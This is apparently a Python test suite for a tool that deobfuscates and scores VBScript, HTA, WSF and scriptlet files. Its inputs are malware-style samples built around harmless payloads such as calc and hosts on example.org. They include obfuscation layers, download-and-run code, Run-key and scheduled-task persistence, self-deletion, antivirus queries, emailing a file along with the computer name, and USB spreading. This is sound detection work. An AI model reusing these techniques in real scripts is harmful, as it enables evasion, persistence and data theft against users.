"""VBScript, HTA, WSF and SCT files as the input. Every script is written here and only names harmless things."""

import base64
from concurrent.futures import ThreadPoolExecutor
from types import SimpleNamespace
import time
import unittest

import unpack
import unpack_source
from unpack_score import score_report
from unpack_wsh_syntax import ENCODED, ENCODED_ORDER, parse

SHELL = 'CreateObject("WScript.Shell").Run '


def read(text, name="a.vbs", seconds=20):
    return unpack_source.read(text if isinstance(text, bytes) else text.encode(), "vbscript", name, seconds)


def done(found, may=False):
    return [(item["action"], item["detail"]) for item in found.actions if item["may"] is may]


def runs(found, may=False):
    return [detail for action, detail in done(found, may) if action == "run"]


def shown(found):
    return found.readable[1].decode() if found.readable else ""


def quoted(code):
    return '"' + code.replace('"', '""') + '"'


def encoded(plain):
    """What the Script Encoder of Windows writes."""
    out, index = [], -1
    escapes = {"\n": "@&", "\r": "@#", ">": "@*", "<": "@!", "@": "@$"}
    for char in plain:
        if char in escapes:
            out.append(escapes[char])
            index += 1
            continue
        code = ord(char)
        index += code < 128
        if code == 9 or 31 < code < 128:
            table = ENCODED[int(ENCODED_ORDER[index % 64])]
            char = next((chr(other) for other in (9, *range(32, 128)) if table[0 if other == 9 else other - 31] == code
                         and chr(other) not in "<>@"), char)
        out.append(char)
    return "#@~^AAAAAA==" + "".join(out) + "AAAAAA==^#~@"


def rc4(key, data):
    state, j, out = list(range(256)), 0, []
    for i in range(256):
        j = (j + state[i] + key[i % len(key)]) % 256
        state[i], state[j] = state[j], state[i]
    i = j = 0
    for value in data:
        i = (i + 1) % 256
        j = (j + state[i]) % 256
        state[i], state[j] = state[j], state[i]
        out.append(value ^ state[(state[i] + state[j]) % 256])
    return bytes(out)


class Disguises(unittest.TestCase):
    def test_hidden_commands_come_out(self):
        code = SHELL + '"calc"'
        raw = code.encode()
        numbers = ",".join(str(n + 7) for n in raw)
        cases = {
            "chr sums": "Execute " + " & ".join(f"Chr({n - 3}+3)" for n in raw),
            "chrw": "ExecuteGlobal " + " & ".join(f"ChrW({n})" for n in raw),
            "split and subtract": f'a = Split("{numbers}", ",")\nFor i = 0 To UBound(a)\n s = s & Chr(a(i) - 7)\nNext\nExecute s',
            "array": f'For Each n In Array({numbers})\n s = s & Chr(n - 7)\nNext\nExecute s',
            "layers": "Execute " + quoted("Execute " + quoted("ExecuteGlobal " + quoted(code))),
            "eval": f"x = Eval({quoted(quoted(code))})\nExecute x",
            "junk marks": "Execute Replace(Replace(" + quoted(code.replace("e", "e#%#")) + ', "#%", ""), "#", "")',
            "reversed": f"Execute StrReverse({quoted(code[::-1])})",
            "hex": f'h = "{raw.hex()}"\nFor i = 1 To Len(h) Step 2\n s = s & Chr(CByte("&H" & Mid(h, i, 2)))\nNext\nExecute s',
            "xor": "For Each n In Array(" + ",".join(str(n ^ 9) for n in raw) + ")\n s = s & Chr(n Xor 9)\nNext\nExecute s",
            "rc4": 'Function r(k, h)\n Dim S(255)\n For i = 0 To 255 : S(i) = i : Next\n For i = 0 To 255\n'
                   '  j = (j + S(i) + Asc(Mid(k, (i Mod Len(k)) + 1, 1))) Mod 256\n  t = S(i) : S(i) = S(j) : S(j) = t\n Next\n'
                   ' i = 0 : j = 0\n For n = 1 To Len(h) Step 2\n  i = (i + 1) Mod 256 : j = (j + S(i)) Mod 256\n'
                   '  t = S(i) : S(i) = S(j) : S(j) = t\n  o = o & Chr(CByte("&H" & Mid(h, n, 2)) Xor S((S(i) + S(j)) Mod 256))\n'
                   f' Next\n r = o\nEnd Function\nExecute r("k3y", "{rc4(b"k3y", raw).hex()}")',
            "alphabet": 'abc = "clacrSOb.WShjet()\\"ipnuR "\nDim p\nFor Each n In Array(' + ",".join(
                str('clacrSOb.WShjet()"ipnuR '.find(c) + 1) for c in 'CreateObject("WScript.Shell").Run "calc"'
                if c in 'clacrSOb.WShjet()"ipnuR ') + ')\n p = p & Mid(abc, n, 1)\nNext\n' + SHELL + '"calc"',
            "base64 through MSXML": 'Set x = CreateObject("MSXML2.DOMDocument").createElement("b")\nx.DataType = "bin.base64"\n'
                                    f'x.Text = "{base64.b64encode(raw).decode()}"\nSet s = CreateObject("ADODB.Stream")\n'
                                    's.Type = 1 : s.Open : s.Write x.nodeTypedValue : s.Position = 0\n'
                                    's.Type = 2 : s.Charset = "us-ascii"\nExecuteGlobal s.ReadText',
            "class and GetRef": 'Class K\n Private Sub Class_Initialize\n  Set f = GetRef("go")\n  f "clac"\n End Sub\nEnd Class\n'
                                f'Sub go(t)\n {SHELL}StrReverse(t)\nEnd Sub\nSet k1 = New K',
            "own text": "data = CreateObject(\"Scripting.FileSystemObject\").OpenTextFile(WScript.ScriptFullName).ReadAll\n"
                        "Execute Replace(Split(data, \"'\" & \"@@\")(1), \"~\", \"\")\n"
                        "'@@CreateObject(\"WSc~ript.Shell\").Run \"ca~lc\"'@@",
            "encoded": encoded(code),
            "separators and continuation": 'On Error Resume Next : Set w = _\n CreateObject("WScript.Shell") : w.Run _\n "calc"',
            "utf-16": b"\xff\xfe" + code.encode("utf-16le"),
        }
        with ThreadPoolExecutor(2) as pool:
            for (kind, text), found in zip(cases.items(), pool.map(read, cases.values())):
                with self.subTest(kind):
                    self.assertIsNone(found.ended)
                    self.assertEqual(runs(found), ["calc"], done(found, True))

    def test_readable_version(self):
        junk = "".join(f"Function j{i}(a)\n j{i} = a + {i}\nEnd Function\nv{i} = {i} * 3\n' junk {i}\n" for i in range(200))
        found = read(junk + 'If x = 1 Then y = 2 : ' + SHELL + 'Replace("c#a#lc", "#", "") Else ' + SHELL +
                     'Chr(100+10) & ChrW(111) & StrReverse("apet") & _\n "d"\nFor i = 1 To 3 : Next\n')
        self.assertEqual(shown(found), 'If x = 1 Then\n    CreateObject("WScript.Shell").Run "calc"\nElse\n'
                                       '    CreateObject("WScript.Shell").Run "notepad"\nEnd If\n')
        self.assertEqual(runs(found, True), ["calc", "notepad"])
        self.assertFalse(parse(shown(found), "vbs")[1].failed)

    def test_readable_keeps_what_has_an_effect(self):
        found = read("Class K\n Sub Class_Initialize\n  " + SHELL + '"calc"\n End Sub\nEnd Class\n'
                     "Function side\n " + SHELL + '"notepad"\nEnd Function\nSet k1 = New K\ny = side\n\' note\n' * 1 +
                     'z = "a" & "b" : WScript.Echo z\n')
        for part in ("Set k1 = New K", "y = side", 'z = "ab"', "WScript.Echo z"):
            self.assertIn(part, shown(found))

    def test_decoder_calls_become_their_text(self):
        found = read('Function d(t)\n For i = 1 To Len(t) Step 2\n  r = r & Chr(CLng("&H" & Mid(t, i, 2)) Xor 5)\n Next\n d = r\n'
                     'End Function\nSet s = CreateObject(d("52566677"&"6c75712b566d606969"))\ns.Run d("666469662b607d60"), 0')
        self.assertIn('CreateObject("WScript.Shell")', shown(found))
        self.assertIn('s.Run "calc.exe", 0', shown(found))


class Steps(unittest.TestCase):
    def test_download_start_and_stay(self):
        found = read('Set h = CreateObject("MSXML2.XMLHTTP")\nh.Open "GET", "http://example.org/a.exe", False\nh.Send\n'
                     'Set s = CreateObject("ADODB.Stream")\ns.Type = 1 : s.Open : s.Write h.responseBody\n'
                     's.SaveToFile "a.exe", 2\n' + SHELL + '"a.exe"\nSet w = CreateObject("WScript.Shell")\n'
                     'w.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\a", w.ExpandEnvironmentStrings("%APPDATA%")\n'
                     'CreateObject("Scripting.FileSystemObject").DeleteFile WScript.ScriptFullName\n')
        actions = done(found)
        self.assertIn(("download", "http://example.org/a.exe to ‹folder of the script›\\a.exe"), actions)
        self.assertIn(("registry", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\a = %APPDATA%"), actions)
        self.assertIn(("delete", "a.vbs"), actions)
        self.assertEqual(runs(found), ["a.exe"])

    def test_code_from_the_web_and_commands_for_other_languages(self):
        script = base64.b64encode("Write-Output 'hi'".encode("utf-16le")).decode()
        found = read('Set h = CreateObject("WinHttp.WinHttpRequest.5.1")\nh.Open "GET", "http://example.org/x", False\nh.Send\n'
                     'Execute h.ResponseText\n' + SHELL + '"%comspec% /c net use z: \\\\example.org\\share"\n' +
                     f'CreateObject("Shell.Application").ShellExecute "powershell.exe", "-nop -enc {script}", "", "runas", 0\n' +
                     SHELL + quoted('mshta vbscript:Execute(' + quoted(SHELL + '"calc":close') + ')'))
        self.assertIn(("unknown-code", "the answer from the web: http://example.org/x"), done(found))
        layers = {layer["format"]: layer["data"] for layer in found.layers if layer["format"] != "vbscript"}
        self.assertEqual(layers, {"batch": b"net use z: \\\\example.org\\share", "powershell": b"Write-Output 'hi'"})
        self.assertIn("calc", runs(found))
        self.assertIn("It asks Windows to run a program as administrator.", found.notes)

    def test_wmi_mail_and_tasks(self):
        found = read('Set w = GetObject("winmgmts:\\\\.\\root\\SecurityCenter2")\n'
                     'For Each p In w.ExecQuery("Select * from AntiVirusProduct")\n n = p.displayName\nNext\n'
                     'For Each p In GetObject("winmgmts:").ExecQuery("Select * from Win32_Process Where Name=\'a.exe\'")\n'
                     ' p.Terminate\nNext\nSet m = CreateObject("Outlook.Application").CreateItem(0)\nm.To = "a@example.org"\n'
                     'm.Subject = "pc " & CreateObject("WScript.Network").ComputerName\nm.Attachments.Add "C:\\Temp\\r.txt"\nm.Send\n'
                     'Set c = CreateObject("CDO.Message")\nc.To = "b@example.org"\n'
                     'c.Configuration.Fields.Item("http://schemas.microsoft.com/cdo/configuration/smtpserver") = "smtp.example.org"\n'
                     'c.Send\nSet s = CreateObject("Schedule.Service") : s.Connect\nSet t = s.NewTask(0)\n'
                     'Set a = t.Actions.Create(0)\na.Path = "notepad.exe"\ns.GetFolder("\\").RegisterTaskDefinition "Up", t, 6, , , 3\n'
                     'GetObject("winmgmts:Win32_Process").Create "calc", Null, Null, pid\n')
        actions = done(found)
        self.assertIn(("send-mail", "to a@example.org; subject pc %COMPUTERNAME%; with C:\\Temp\\r.txt"), actions)
        self.assertIn(("send-mail", "to b@example.org; through smtp.example.org"), actions)
        self.assertIn(("persist", "schtasks /create /tn Up /tr notepad.exe"), actions)
        self.assertIn(("end-process", "a.exe"), done(found, True))
        self.assertEqual(runs(found), ["calc"])
        self.assertIn("It asks Windows which security programs are installed.", found.notes)

    def test_sticks_shortcuts_office_and_the_browser(self):
        found = read('Set f = CreateObject("Scripting.FileSystemObject")\nFor Each d In f.Drives\n If d.DriveType = 1 Then\n'
                     '  f.CopyFile WScript.ScriptFullName, d.Path & "\\a.vbs"\n End If\nNext\n'
                     'Set sh = CreateObject("WScript.Shell")\nSet l = sh.CreateShortcut(sh.SpecialFolders("Startup") & "\\x.lnk")\n'
                     'l.TargetPath = "C:\\Temp\\x.exe" : l.Save\nSet x = CreateObject("Excel.Application")\n'
                     'x.ExecuteExcel4Macro "CALL(""user32"",""MessageBoxA"")"\n'
                     'CreateObject("InternetExplorer.Application").Navigate "http://example.org/"\nsh.SendKeys "{ENTER}"\n')
        self.assertIn(("copy", "a.vbs to ‹drive›:\\a.vbs"), done(found, True))
        self.assertIn(("persist", "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk (shortcut that starts "
                                  "C:\\Temp\\x.exe)"), done(found))
        self.assertIn(("inject", "a macro into Excel"), done(found))
        self.assertIn(("navigate", "http://example.org/"), done(found))
        self.assertIn(("input", "keys {ENTER}"), done(found))

    def test_written_scripts_are_followed_and_kept(self):
        found = read('Set f = CreateObject("Scripting.FileSystemObject")\nSet t = f.CreateTextFile("b.vbs")\n'
                     f't.Write {quoted(SHELL + chr(34) + "mspaint" + chr(34))}\nt.Close\n'
                     'Set t = f.CreateTextFile("c.bat")\nt.WriteLine "echo hi"\nt.Close\n' + SHELL + '"wscript b.vbs"')
        self.assertIn("mspaint", runs(found))
        self.assertEqual({(layer["name"], layer["format"]) for layer in found.layers}, {("b.vbs", None), ("c.bat", "batch")})

    def test_folders_keep_their_names_in_paths_and_written_files(self):
        found = read('Set sh = CreateObject("WScript.Shell")\nsh.CurrentDirectory = sh.ExpandEnvironmentStrings("%TEMP%")\n'
                     'Set t = CreateObject("Scripting.FileSystemObject").CreateTextFile("c.bat")\n'
                     't.WriteLine "copy " & WScript.ScriptFullName & " " & sh.SpecialFolders("Desktop")\nt.Close\n' + SHELL + '"c.bat"')
        self.assertIn(("write", "%TEMP%\\c.bat"), done(found))
        self.assertEqual([layer["data"] for layer in found.layers], [b"copy .\\a.vbs %USERPROFILE%\\Desktop\r\n"])

    def test_a_restart_as_administrator_is_followed(self):
        found = read('If Not WScript.Arguments.Named.Exists("e") Then\n CreateObject("Shell.Application").ShellExecute "wscript.exe", '
                     'Chr(34) & WScript.ScriptFullName & Chr(34) & " /e", "", "runas", 1\n WScript.Quit\nEnd If\n' + SHELL + '"calc"')
        self.assertIn("calc", runs(found))

    def test_unknown_values_stay_in_the_text(self):
        found = read('n = CreateObject("WScript.Network").UserName\np = "C:\\Users\\" & n & "\\" & mystery\n' + SHELL +
                     '"cmd /c dir " & p\nIf mystery = "x" Then ' + SHELL + '"calc"')
        self.assertEqual(runs(found), ["cmd /c dir C:\\Users\\%USERNAME%\\‹unknown›"])
        self.assertEqual(runs(found, True), ["calc"])

    def test_a_logon_script_stays_calm(self):
        found = read('On Error Resume Next\nSet net = CreateObject("WScript.Network")\n'
                     'Set fso = CreateObject("Scripting.FileSystemObject")\n'
                     'If Not fso.DriveExists("H:") Then net.MapNetworkDrive "H:", "\\\\server\\home\\" & net.UserName\n'
                     'Set log = fso.OpenTextFile(CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\\l.log", 8, True)\n'
                     'For Each o In GetObject("winmgmts:\\\\.\\root\\cimv2").ExecQuery("SELECT * FROM Win32_OperatingSystem")\n'
                     ' log.WriteLine Now & " " & o.Caption\nNext\nlog.Close\n')
        self.assertEqual({action for action, _ in done(found)}, {"checks", "append"})
        self.assertEqual(done(found, True), [("connect", "H: \\\\server\\home\\%USERNAME%")])
        self.assertFalse(found.readable)


class Field(unittest.TestCase):
    """Techniques that scripts in the wild use, written here with harmless names."""

    def test_clock_waits_and_long_counting_loops(self):
        found = read('u = DateAdd("s", 2, Now())\nDo Until (Now() > u)\n h = h + ")"\nLoop\n'
                     'for i = 0 to 2152515\n a = Replace(a, "x", "y")\n k = k+1\nnext\n'
                     + SHELL + '"n" & (Asc(Mid(h, 24223, 1)) - 40) & "-" & (k - 2152515)\n')
        self.assertEqual(runs(found), ["n1-1"])

    def test_methods_of_a_class_call_each_other_and_answers_are_saved(self):
        found = read('Set p = New W\nIf Not p.Run("http://example.org/a.ps1") Then WScript.Quit 1\nClass W\n Private fs, web\n'
                     ' Public Function Run(u)\n  Set fs = CreateObject("Scripting.FileSystemObject")\n'
                     '  Set web = CreateObject("MSXML2.XMLHTTP")\n  If Not Fetch(u) Then Exit Function\n  Go\n  Run = True\n End Function\n'
                     ' Private Function Fetch(u)\n  web.Open "GET", u, False\n  web.Send\n  If web.Status <> 200 Then Exit Function\n'
                     '  Set f = fs.CreateTextFile("C:\\Temp\\a.ps1", True)\n  f.Write web.ResponseText\n  f.Close\n  Fetch = True\n'
                     ' End Function\n Private Sub Go\n  ' + SHELL + '"powershell -file C:\\Temp\\a.ps1"\n End Sub\nEnd Class\n')
        self.assertIn(("download", "http://example.org/a.ps1 to C:\\Temp\\a.ps1"), done(found) + done(found, True))

    def test_jscript_answer_through_a_function_is_saved(self):
        text = ('<job><script language="JScript"><![CDATA[\nvar h = new ActiveXObject("MSXML2.XMLHTTP");\n'
                'var f = new ActiveXObject("Scripting.FileSystemObject");\n'
                'function get() { h.open("GET", "http://example.org/n.ps1", false); h.send();\n'
                '  return h.status === 200 ? h.responseText : null; }\nvar d = get();\n'
                'if (d !== null) { var w = f.CreateTextFile("C:\\\\Temp\\\\n.ps1", true); w.Write(d); w.Close(); }\n]]></script></job>\n')
        found = read(text, "a.wsf")
        self.assertIn(("download", "http://example.org/n.ps1 to C:\\Temp\\n.ps1"), done(found) + done(found, True))
        self.assertIn("javascript", [layer["format"] for layer in found.layers])

    def test_code_in_a_variable_of_the_environment(self):
        code = "Write-Output 'hello' # " + "x" * 80
        found = read('Set w = CreateObject("WScript.Shell")\nw.Environment("Process")("Note") = "' + code + '"\n'
                     'w.Run "cmd /c echo %Note% | %Other% -"\nw.Run "po" & z & " -NoProfile -Command ""iex $env:Note"""\n')
        self.assertIn(("powershell", code), [(layer["format"], layer["data"].decode().strip()) for layer in found.layers])

    def test_a_long_text_beats_a_decoy(self):
        long = "echo " + "t" * 250
        found = read('If Len(x.y) > 3 Then a = "' + long + '" Else a = "zzz"\n' + SHELL + 'a\n')
        self.assertIn(long, runs(found) + runs(found, True))

    def test_what_ping_answers_for_a_name_that_cannot_exist(self):
        found = read('Set w = CreateObject("WScript.Shell")\nt = w.Exec("ping ab12.34cd").StdOut.ReadAll()\n'
                     'w.Run Left(t, 4) & Mid(t, InStr(1, t, "34cd"), 4)\n')
        self.assertEqual(runs(found)[-1], "Ping34cd")

    def test_written_text_under_a_condition_is_kept(self):
        found = read('Set f = CreateObject("Scripting.FileSystemObject")\nIf x.y Then\n'
                     ' f.CreateTextFile("C:\\a.ps1").Write "Write-Output 1"\nEnd If\n')
        self.assertIn(b"Write-Output 1", [layer["data"].strip() for layer in found.layers])


class Ordinary(unittest.TestCase):
    """Scripts of an administrator: what they do is listed, and none of it counts as harmful."""

    def check(self, text, name, expected, absent=("download", "persist", "unknown-code", "request")):
        found = read(text, name)
        self.assertIsNone(found.ended)
        actions = done(found) + done(found, True)
        kinds = {kind for kind, _ in actions}
        self.assertTrue(set(expected) <= kinds, actions)
        self.assertFalse(set(absent) & kinds, actions)
        result = score_report({"behavior": [{"kind": a["action"], "detail": a["detail"], "may": a["may"]} for a in found.actions]})
        self.assertLess(result["value"], 15, result["reasons"])

    def test_inventory(self):
        self.check('Set fs = CreateObject("Scripting.FileSystemObject")\nSet out = fs.CreateTextFile("C:\\Reports\\inventory.csv", True)\n'
                   'Set wmi = GetObject("winmgmts:\\\\.\\root\\cimv2")\n'
                   'For Each os In wmi.ExecQuery("SELECT * FROM Win32_OperatingSystem")\n out.WriteLine os.Caption & ";" & os.Version\n'
                   'Next\nFor Each d In wmi.ExecQuery("SELECT * FROM Win32_LogicalDisk")\n out.WriteLine d.DeviceID & ";" & d.FreeSpace\n'
                   'Next\nout.Close\nWScript.Echo "done"\n', "a.vbs", ["write"])

    def test_log_rotation(self):
        self.check('Set fs = CreateObject("Scripting.FileSystemObject")\nFor Each f In fs.GetFolder("C:\\Logs").Files\n'
                   ' If DateDiff("d", f.DateLastModified, Now) > 30 Then\n  fs.MoveFile f.Path, "C:\\Logs\\old\\"\n End If\nNext\n'
                   'If fs.FileExists("C:\\Logs\\app.log") Then fs.DeleteFile "C:\\Logs\\app.log"\n', "a.vbs", ["delete"])

    def test_drive_mapping(self):
        self.check('On Error Resume Next\nSet n = CreateObject("WScript.Network")\nn.RemoveNetworkDrive "S:", True, True\n'
                   'n.MapNetworkDrive "S:", "\\\\server\\share"\n'
                   'If Err.Number <> 0 Then MsgBox "No share for " & n.UserName\n', "a.vbs", [])

    def test_form_page(self):
        self.check('<html><head><hta:application id="a"><script language="VBScript">\nSub Save\n'
                   ' Set fs = CreateObject("Scripting.FileSystemObject")\n'
                   ' Set f = fs.OpenTextFile("C:\\Data\\names.txt", 8, True)\n f.WriteLine document.getElementById("name").value\n'
                   ' f.Close\nEnd Sub\n</script></head><body><input id="name"><button onclick="Save">Save</button></body></html>\n',
                   "a.hta", ["append"])

    def test_two_jobs(self):
        self.check('<package><job id="list"><script language="VBScript">\nSet fs = CreateObject("Scripting.FileSystemObject")\n'
                   'WScript.Echo fs.GetFolder("C:\\Data").Files.Count\n</script></job>\n<job id="note">'
                   '<script language="JScript">\nvar w = new ActiveXObject("WScript.Shell");\nw.LogEvent(0, "nightly run");\n'
                   '</script></job></package>\n', "a.wsf", [])


class Containers(unittest.TestCase):
    def test_hta(self):
        found = read('<html><head><HTA:APPLICATION ID="app"><object id="sh" classid="clsid:72C24DD5-D70A-438B-8A42-98424B88AFB8">'
                     '</object><script language="VBScript">\nDim word\nSub Window_OnLoad\n word = document.getElementById("b").innerText\n'
                     ' sh.Run "cmd /c " & StrReverse(word)\nEnd Sub\nSub Clicked\n sh.Run "notepad"\nEnd Sub\n</script>\n'
                     '<script language="JScript">new ActiveXObject("WScript.Shell").Run("calc");</script></head>'
                     '<body><div id="b">olleh ohce</div><button onclick="Clicked">x</button></body></html>', "a.hta")
        self.assertEqual(runs(found), ["calc", "cmd /c echo hello"])
        self.assertEqual(runs(found, True), ["notepad"])
        self.assertIn("mshta.exe", found.notes[0])
        self.assertIn("' Part 1 of 3: VBScript", shown(found))
        self.assertIn("// Part 2 of 3: JScript", shown(found))

    def test_wsf_jobs_and_shared_names(self):
        found = read('<package><job id="one"><reference object="ADODB.Stream"/><object id="sh" progid="WScript.Shell"/>\n'
                     '<script language="VBScript"><![CDATA[\nname1 = "ca" & "lc"\n]]></script>\n'
                     '<script language="JScript">sh.Run(name1);</script></job>\n'
                     '<job id="two"><script language="VBScript">CreateObject("WScript.Shell").Run "notepad"</script></job></package>',
                     "a.wsf")
        self.assertEqual(runs(found), ["calc"])
        self.assertEqual(runs(found, True), ["notepad"])
        self.assertIn("job one", shown(found))

    def test_scriptlet(self):
        found = read('<?XML version="1.0"?><scriptlet><registration progid="x"><script language="JScript"><![CDATA['
                     'new ActiveXObject("WScript.Shell").Run("calc");]]></script></registration></scriptlet>', "a.sct")
        self.assertEqual(runs(found), ["calc"])


class Ends(unittest.TestCase):
    def test_loops_and_waits_end_and_say_so(self):
        tail = "\n" + SHELL + '"calc"'
        for text, words in (("Do While True\nLoop" + tail, "loop runs longer"),
                            ('s = "a"\nFor i = 1 To 1000000000\n s = s & s\nNext' + tail, "loop runs longer"),
                            ('Do\n WScript.Sleep 60000\n ' + SHELL + '"cmd /c echo t"\nLoop', "for ever")):
            with self.subTest(text):
                started = time.monotonic()
                found = read(text)
                self.assertIsNone(found.ended)
                self.assertLess(time.monotonic() - started, 20)
                self.assertTrue(any(words in note for note in found.notes), found.notes)

    def test_much_junk_is_read_fast(self):
        junk = ("' " + "junk " * 20 + "\r\n") * 50_000
        started = time.monotonic()
        found = read(junk + SHELL + '"calc"\r\n' + junk)
        self.assertEqual(runs(found), ["calc"])
        self.assertEqual(shown(found), SHELL + '"calc"\n')
        self.assertLess(time.monotonic() - started, 10)

    def test_text_that_is_no_script(self):
        found = read("@@@ this is ( not <<<\n")
        self.assertIsNone(found.ended)
        self.assertTrue(any("could not read" in note for note in found.notes), found.notes)
        self.assertIsNone(read("").ended)

    def test_a_script_that_begins_like_compressed_data(self):
        opts = SimpleNamespace(recursive=True)
        self.assertEqual(unpack.identify(b'x = 1\r\n' + SHELL.encode() + b'"calc"\r\n', opts, "a.vbs", True), "vbscript")


if __name__ == "__main__":
    unittest.main()
